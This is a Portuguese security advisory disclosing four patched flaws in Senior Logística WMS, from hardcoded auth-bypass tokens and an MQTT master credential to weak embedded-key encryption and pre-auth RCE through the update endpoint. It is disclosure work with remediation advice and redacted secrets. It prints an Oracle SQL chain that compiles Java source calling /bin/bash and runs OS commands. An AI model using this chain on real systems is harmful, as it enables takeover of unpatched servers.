---
title: "De Credenciais Embutidas a RCE Pré-Autenticação no Senior WMS"
description: "Quatro vulnerabilidades no Senior Logística WMS — de tokens embutidos de bypass de autenticação a uma cadeia completa de execução remota de código pré-autenticação — encontradas por análise estática e dinâmica de uma imagem Docker pública."
seoTitle: "Senior WMS: de Credenciais Embutidas a RCE Pré-Auth (CVSS 10.0)"
seoDescription: "Quatro vulnerabilidades no Senior Logística WMS, de tokens embutidos a RCE não autenticado, encontradas decompilando uma imagem Docker pública."
pubDate: 2026-12-03
severity: "Critical"
tags: ["CVE", "Hardcoded Credentials", "RCE", "Java", "Oracle", "Responsible Disclosure"]
---

## Visão geral

O Senior Logística WMS é um sistema de gestão de armazéns desenvolvido pela [Senior Sistemas](https://www.senior.com.br/), uma das maiores empresas de software corporativo do Brasil. Durante a análise de uma imagem Docker disponível publicamente (`seniorlogistica/wms-backend`, pública no Docker Hub com mais de 65.000 pulls), identifiquei quatro vulnerabilidades que, encadeadas, permitem a um atacante remoto não autenticado alcançar o comprometimento total do sistema operacional.

Todas as quatro foram confirmadas pelo fornecedor e corrigidas nas versões **8.12.8.340** e **8.12.8.341**. Os IDs de CVE estão pendentes de atribuição via MITRE.

| ID | Vulnerabilidade | CWE | CVSS 4.0 |
|----|--------------|-----|----------|
| CAN-2026-2039334 | RCE pré-autenticação via subsistema de atualização | CWE-306 | 10.0 Crítica |
| CAN-2026-2039781 | Tokens embutidos de bypass de autenticação | CWE-798 | 9.3 Crítica |
| CAN-2026-2039780 | Credencial mestre embutida do broker MQTT | CWE-798 | 8.8 Alta |
| CAN-2026-2039335 | Criptografia fraca com chave embutida | CWE-327 | 8.2 Alta |

> Material de chave literal (tokens, senhas, salts) está redigido em todo o texto. Instâncias sem patch ainda existem em produção; o objetivo aqui é explicar a classe da falha, não entregar um exploit pronto para copiar e colar.

## Metodologia

Toda a superfície de ataque foi reconstruída a partir da análise estática e dinâmica da imagem Docker pública — nenhum sistema de produção foi tocado. A imagem embarca todo o backend como um conjunto de arquivos Java:

- `wms-server-8.12.8.292.jar` — camada REST, filtro de autenticação, orquestração de atualização
- `wms-atualizador-2.2.25.jar` — parsing e execução dos arquivos de atualização
- `wms-print-messaging-server-2.0.4.jar` — broker MQTT embarcado
- `wms-core-2.0.6.jar` — utilitários compartilhados, incluindo as rotinas de criptografia

Decompilar esses arquivos (e, em vários casos, executar as classes embarcadas diretamente contra uma instância local do Oracle XE via reflexão) foi suficiente para confirmar cada achado de ponta a ponta.

## 1. Tokens embutidos de bypass de autenticação

**CWE-798 · CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H → 9.3 Crítica**

O filtro de autenticação REST, `br.srv.silt.wmsenterprise.server.support.configuration.JerseyAuthenticationFilter`, valida tokens bearer em `validateToken()`. Antes de qualquer busca de sessão, ele faz um short-circuit sobre dois literais de string embutidos:

```java
private void validateToken(String token) throws Exception {
    if ("[REDACTED_B64_1]".equals(token) || "[REDACTED_B64_2]".equals(token)) {
        return;                         // ← early return bypasses all validation
    }
    if (!TsunamiMain.getInstance().getSessionControl().isLogIn(token)) {
        throw new DefaultClientException("Unauthorized");
    }
    // ...
}
```

Os dois literais são strings Base64 que decodificam para identificadores estáticos de tipo de cliente (um coletor de mão e o front-end web). Enviar qualquer um deles como `Authorization: Bearer <token>` retorna normalmente, e a requisição é servida com privilégios totais de sessão.

O mesmo método `filter()` contém um bypass secundário: qualquer requisição cujo caminho comece com `rest/`, `api-docs`, `openapi` ou `swagger-ui` também retorna cedo, expondo a superfície de documentação da API sem autenticação.

**Superfície alcançável:** cerca de 2.483 endpoints REST sob `/webresources/*`, incluindo:

- `/webresources/UsuarioService/*` — administração de usuários
- `/webresources/AcompanhamentoSaidaNotaFiscalCRUD/*` — rastreamento de expedição de notas fiscais
- `/webresources/DepositanteCRUD/*` — dados de depositante (tenant)
- `/webresources/AtualizacaoService/*` — a orquestração de atualização usada no achado nº 4

**Verificação:** invocando o filtro real a partir do JAR embarcado via reflexão, um token inválido chega ao caminho `isLogIn()` (que lança exceção porque `SessionControl` não está inicializado no harness), enquanto cada token mágico retorna sem exceção — confirmando que o ramo de bypass é a única diferença de fluxo de controle.

## 2. Credencial mestre embutida do broker MQTT

**CWE-798 · CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:L/VA:L → 8.8 Alta**

O Senior WMS embarca um broker MQTT Moquette para comunicação com periféricos de impressão. O wrapper de autenticação, `MQTTServerAuthenticationWrapper.checkValid()`, concede uma conta mestre comparando a senha fornecida contra um ciphertext embutido:

```java
public boolean checkValid(String clientId, String username, byte[] password) {
    if (SERVER_MAIN_CLIENT.equalsIgnoreCase(clientId)) {
        return SERVER_MAIN_CLIENT.equalsIgnoreCase(username)
            && decrypt("[REDACTED_CIPHERTEXT]").equals(decrypt(password));
    }
    return this.interfaceAuth.authUser(username, decrypt(new String(password, UTF_8)));
}
```

Como `decrypt()` é determinístico, o atacante nem precisa recuperar o texto em claro — repetir o ciphertext embutido como o array de bytes bruto da senha satisfaz a verificação de igualdade. Pior ainda, a política de autorização do broker não aplica nenhum escopo de tópico:

```java
private IAuthorizatorPolicy authorizatorPolicy = new IAuthorizatorPolicy() {
    public boolean canWrite(Topic topic, String user, String client) { return true; }
    public boolean canRead(Topic topic, String user, String client)  { return true; }
};
```

O broker escuta em `0.0.0.0`. Qualquer atacante com alcance de rede, portanto, ganha leitura/escrita total em todos os tópicos — interceptando jobs de impressão (notas fiscais, etiquetas de envio, metadados de armazém) e injetando mensagens forjadas de status/acknowledgement em que a lógica de negócio do WMS confia. Em implantações multi-tenant, isso cruza fronteiras entre tenants.

Notavelmente, o texto em claro dessa credencial é reutilizado em outro ponto (ver achado nº 4) — uma única constante vazada atravessando duas fronteiras de segurança não relacionadas.

## 3. Criptografia fraca com chave embutida

**CWE-327 · CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:N/VC:H/VI:N/VA:N/SC:H → 8.2 Alta**

`br.com.senior.core.util.Encriptador` é o utilitário genérico usado para proteger segredos em repouso — mais importante, as senhas de conexão de banco de dados. Seu inicializador estático é um exemplo de manual de criptografia quebrada:

```java
private static final String ALGORITHM = "PBEWithMD5AndDES";   // 56-bit DES + MD5, deprecated

static {
    SecretKeyFactory skf = SecretKeyFactory.getInstance(ALGORITHM);
    byte[] salt = new byte[] { /* [REDACTED] 8 hardcoded bytes */ };
    ps = new PBEParameterSpec(salt, 20);                       // 20 iterations
    ks = new PBEKeySpec("[REDACTED_76_CHAR_PASSWORD]".toCharArray());
    skey = skf.generateSecret(ks);
}
```

O algoritmo é obsoleto, o salt e a senha PBE são embutidos, e a KDF roda apenas 20 iterações (a orientação moderna é ≥600.000 para PBKDF2). Como o JAR é distribuído publicamente e o material de chave é idêntico em cada instalação, qualquer valor que esse utilitário tenha criptografado pode ser descriptografado offline. Recuperar uma senha de banco armazenada exige acesso ao blob criptografado no sistema de arquivos do host (`connection.properties`), razão pela qual isso é classificado como Alta (vetor local) e não Crítica.

## 4. Execução remota de código pré-autenticação via subsistema de atualização

**CWE-306 · CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H → 10.0 Crítica**

O subsistema de atualização combina três falhas independentes em uma RCE não autenticada.

**(a) Sem autenticação.** O `AtualizacaoServiceJerseyHandler` expõe o ciclo de vida de atualização via REST com a autenticação explicitamente desabilitada:

```java
@RestNoAuthentication          // ← no auth required
@Singleton
@Path("AtualizacaoService")
public class AtualizacaoServiceJerseyHandler {
    @Path("createUpdateController") @POST
    public void createUpdateController(/* fileName, logFileName */) { ... }

    @Path("startUpdate") @POST
    public void startUpdate(/* updateKey */) { ... }
}
```

**(b) Chave embutida do arquivo de atualização.** A senha de criptografia dos pacotes de atualização está embutida em `AtualizacaoServiceImpl`, e é o mesmo texto em claro da credencial mestre do MQTT do achado nº 2:

```java
this.updateController
    .setDataSource(getDataSource())
    .scanFile(getUploedUpdateFile(fileName), "[REDACTED_KEY]")   // hardcoded
    .generateLog(getLogFile(logFileName));
```

A descriptografia usa o `BasicTextEncryptor` do Jasypt (de novo PBE/MD5/DES), então qualquer um com o JAR consegue forjar um pacote que o servidor aceitará. O arquivo de atualização é um JSON com campos criptografados, validado de forma frouxa:

```java
public void validate() {
    if (!"WMS".equals(this.word)) {                 // a field must decrypt to "WMS"
        throw new DecryptionImpossibleInvalidPasswordException();
    }
    if (this.updateObjects.size() != Integer.parseInt(this.contentSize)) {
        throw new UpdateErrorException(...);        // declared count must match
    }
}
```

**(c) Execução de SQL não sanitizado.** Cada objeto de atualização descriptografado é passado direto para o driver Oracle com o escape processing desabilitado:

```java
private void executeOnDB(UpdateObject updateObject) throws SQLException {
    Statement statement = this.dataSource.getConnection().createStatement();
    statement.setEscapeProcessing(false);
    statement.executeUpdate(updateObject.getContent());   // ← arbitrary SQL
}
```

### Encadeando para execução de comando no SO

Com SQL arbitrário contra o Oracle rodando como um usuário de nível DBA (a imagem distribuída provisiona exatamente isso), a escalada para o sistema operacional é um único pacote forjado. Múltiplos objetos de atualização são ordenados alfabeticamente por `objectName` e executados em sequência:

```sql
-- object a1: define a Java method that shells out
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "RCE_SHOT" AS
import java.io.*;
public class RCE_SHOT {
  public static String exec(String cmd) throws Exception {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/bash","-c",cmd});
    // ... capture stdout ...
  }
}
-- object a2: PL/SQL wrapper
CREATE OR REPLACE FUNCTION rce_shot_exec(cmd VARCHAR2) RETURN VARCHAR2
AS LANGUAGE JAVA NAME 'RCE_SHOT.exec(java.lang.String) return java.lang.String';
-- object a3+: execute and persist proof
INSERT INTO RCE_SHOT_PROOF (cmd, output) VALUES ('id', rce_shot_exec('/usr/bin/id'));
```

Conduzindo o `UpdateController` embarcado contra uma instância de laboratório do Oracle XE, a cadeia executou de ponta a ponta e retornou:

```
id → uid=54321(oracle) gid=54321(oinstall) groups=54321(oinstall),54322(dba),
     54323(oper),54324(backupdba),54325(dgdba),54326(kmdba),54330(racdba)
```

Execução total de comando no SO como o usuário `oracle` (grupo DBA), a partir de uma única requisição não autenticada — sem credenciais, sem interação do usuário. O ambiente do processo também vazou mais segredos, ampliando a movimentação lateral (redigidos aqui).

## O padrão

Cada achado é explorável de forma independente, mas juntos eles expõem um problema de projeto sistêmico: **segredos embutidos empilhados**, com uma única constante em texto claro (`[REDIGIDO]`) servindo simultaneamente como a senha mestre do MQTT e a chave de criptografia do arquivo de atualização. Um único valor vazado cruza fronteiras de confiança não relacionadas, e o subsistema de atualização sozinho rende RCE não autenticada sem pré-requisitos. O achado nº 1 (os tokens mágicos) torna toda outra superfície autenticada alcançável também, mas não é sequer necessário para o pior cenário.

## Linha do tempo da divulgação

| Data | Evento |
|------|-------|
| 2026-10-31 | Vulnerabilidades descobertas por análise da imagem Docker pública |
| 2026-10-31 | Divulgação privada ao fornecedor com detalhes completos e PoCs |
| 2026-11-13 | Follow-up após 13 dias sem resposta |
| 2026-11-16 | Escalonamento ao DPO do fornecedor |
| 2026-11-30 | Fornecedor confirmou todas as quatro vulnerabilidades |
| 2026-12-02 | Fornecedor publicou correções e crédito nas notas de versão (8.12.8.340 / 8.12.8.341) |
| 2026-12-03 | IDs de CVE submetidos ao MITRE; divulgação pública |

## Correção

Atualize para o Senior Logística WMS **8.12.8.340** ou posterior (8.12.8.341 para a correção de criptografia). Além de atualizar:

- Rotacione toda credencial de banco que foi protegida pelo utilitário legado `Encriptador` — a chave antiga é pública.
- Restrinja a exposição de rede do backend e do broker MQTT a hosts confiáveis.
- Audite a instância Oracle em busca de objetos `CREATE JAVA SOURCE` inesperados.

## Conclusão

No fim, toda imagem Docker pública é uma leitura aberta do seu código-fonte. Segredos embutidos, anotações de autenticação desabilitadas e SQL não sanitizado são todos trivialmente descobríveis assim que o artefato se torna público — projete sua segurança assumindo exatamente isso.

---

*Divulgado de forma responsável por Guilherme Mury (kilserv). A Senior Sistemas reconheceu a contribuição em suas notas de versão oficiais.*
